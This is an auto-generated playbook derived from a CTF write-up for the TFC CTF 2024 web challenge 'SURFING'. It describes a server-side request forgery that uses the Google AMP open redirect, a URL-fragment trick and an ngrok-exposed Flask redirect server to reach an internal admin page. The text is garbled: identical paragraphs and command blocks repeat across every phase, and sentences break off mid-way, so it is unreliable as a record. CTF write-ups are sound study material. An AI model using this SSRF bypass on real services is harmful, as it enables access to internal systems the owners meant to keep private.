# SURFING

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E13CBEF9D89A8B23`
> Repository: siunam321/CTF-Writeups
> Original path: TFC-CTF-2024/Web/SURFING/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TFC-CTF-2024/Web/SURFING/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** TFC CTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 42 solves / 356 points Author: @skyv3il Difficulty: Easy Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

Solved by: @siunam 42 solves / 356 points Author: @skyv3il Difficulty: Easy Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for SURFING and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, python

## Phases

### enumeration: Enumeration

Index page: In here, we can submit a URL with domain google.com. Let's try it! Hmm... The URL must starts with http://google.com/. Let's try again! Now we get response from http://google.com/! Burp Suite HTTP history: When we clicked the "Fetch Content" button, it'll sends a GET request to /get with parameter url. After that, the server will response back to us with the provided URL's content. Hmm... Basically what this web application does is send requests to the user's provided URL. It's also

Documented artifact:
The requested URL /.png was not found on this server.[...]

**Expected:** http://google.com/amp/s/example.com

### enumeration: Enumeration (command 2)

Index page: In here, we can submit a URL with domain google.com. Let's try it! Hmm... The URL must starts with http://google.com/. Let's try again! Now we get response from http://google.com/! Burp Suite HTTP history: When we clicked the "Fetch Content" button, it'll sends a GET request to /get with parameter url. After that, the server will response back to us with the provided URL's content. Hmm... Basically what this web application does is send requests to the user's provided URL. It's also

Documented artifact:

**Expected:** http://google.com/amp/s/example.com

### enumeration: Enumeration (command 3)

Index page: In here, we can submit a URL with domain google.com. Let's try it! Hmm... The URL must starts with http://google.com/. Let's try again! Now we get response from http://google.com/! Burp Suite HTTP history: When we clicked the "Fetch Content" button, it'll sends a GET request to /get with parameter url. After that, the server will response back to us with the provided URL's content. Hmm... Basically what this web application does is send requests to the user's provided URL. It's also

Documented artifact:
http://googleads.g.doubleclick.net/pcs/click?adurl=http://example.com/

**Expected:** http://google.com/amp/s/example.com

### exploitation: Exploitation

Armed with above information, we can try to redirect the server's request to localhost:8000 via Google AMP open redirect: Huh? Google respond 404 to us? Oh, I forgot the server appends .png to our provided URL. To fix this, we can add a URI fragment (#, URL encoded: %23) at the end of the localhost's port: Now we're getting HTTP status code "500 INTERNAL SERVER ERROR"... To figure out why this weird behavior, we can setup our own HTTP server for testing. Setup a simple HTTP server using Python's

```bash
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SURFING)-[2024.08.04|22:11:44(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** http://google.com/amp/s/localhost:8000
...
http://google.com/amp/s/localhost:8000/%23
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SURFING)-[2024.08.04|22:11:44(HKT)]
└> ngrok http 80 --scheme http 
[...]
Forwarding                    http://cc7d-{REDACTED}.ngrok-free.app -> http://localhost:80             
[...]
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SURFING)-[2024.08.04|22:17:58(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://66ea-{REDACTED}.ngrok-free.app -> http://localhost:80            
[...]
...
[...]
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
127.0.0.1 - - [04/Aug/2024 22:18:41] "GET / HTTP/1.1" 200 -
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SURFING)-[2024.08.04|22:40:21(HKT)]
└> python3 app.py           
 * Serving Flask app 'app'
 * Debug mode: on
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on all addresses (0.0.0.0)
 * Running on http://127.0.0.1:80
 * Running on http://{target_ip}:80
[...]

### exploitation: Exploitation (command 2)

Armed with above information, we can try to redirect the server's request to localhost:8000 via Google AMP open redirect: Huh? Google respond 404 to us? Oh, I forgot the server appends .png to our provided URL. To fix this, we can add a URI fragment (#, URL encoded: %23) at the end of the localhost's port: Now we're getting HTTP status code "500 INTERNAL SERVER ERROR"... To figure out why this weird behavior, we can setup our own HTTP server for testing. Setup a simple HTTP server using Python's

```python
#!/usr/bin/env python3
from flask import Flask, redirect

app = Flask(__name__)

@app.route('/')
def indexRedirect():
    redirectUrl = 'http://localhost:8000/'
    return redirect(redirectUrl)

if __name__ == '__main__':
    app.run('0.0.0.0', port=80, debug=True)
```

**Expected:** http://google.com/amp/s/localhost:8000
...
http://google.com/amp/s/localhost:8000/%23
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SURFING)-[2024.08.04|22:11:44(HKT)]
└> ngrok http 80 --scheme http 
[...]
Forwarding                    http://cc7d-{REDACTED}.ngrok-free.app -> http://localhost:80             
[...]
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SURFING)-[2024.08.04|22:17:58(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://66ea-{REDACTED}.ngrok-free.app -> http://localhost:80            
[...]
...
[...]
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
127.0.0.1 - - [04/Aug/2024 22:18:41] "GET / HTTP/1.1" 200 -
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SURFING)-[2024.08.04|22:40:21(HKT)]
└> python3 app.py           
 * Serving Flask app 'app'
 * Debug mode: on
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on all addresses (0.0.0.0)
 * Running on http://127.0.0.1:80
 * Running on http://{target_ip}:80
[...]

### exploitation: Exploitation (command 3)

Armed with above information, we can try to redirect the server's request to localhost:8000 via Google AMP open redirect: Huh? Google respond 404 to us? Oh, I forgot the server appends .png to our provided URL. To fix this, we can add a URI fragment (#, URL encoded: %23) at the end of the localhost's port: Now we're getting HTTP status code "500 INTERNAL SERVER ERROR"... To figure out why this weird behavior, we can setup our own HTTP server for testing. Setup a simple HTTP server using Python's

Documented artifact:

    Admin Login

    
        Username:
        

        Password:

**Expected:** http://google.com/amp/s/localhost:8000
...
http://google.com/amp/s/localhost:8000/%23
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SURFING)-[2024.08.04|22:11:44(HKT)]
└> ngrok http 80 --scheme http 
[...]
Forwarding                    http://cc7d-{REDACTED}.ngrok-free.app -> http://localhost:80             
[...]
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SURFING)-[2024.08.04|22:17:58(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://66ea-{REDACTED}.ngrok-free.app -> http://localhost:80            
[...]
...
[...]
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
127.0.0.1 - - [04/Aug/2024 22:18:41] "GET / HTTP/1.1" 200 -
...
┌[siunam♥Mercury]-(~/ctf/TFC-CTF-2024/Web/SURFING)-[2024.08.04|22:40:21(HKT)]
└> python3 app.py           
 * Serving Flask app 'app'
 * Debug mode: on
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on all addresses (0.0.0.0)
 * Running on http://127.0.0.1:80
 * Running on http://{target_ip}:80
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TFC-CTF-2024/Web/SURFING/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TFC-CTF-2024/Web/SURFING/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
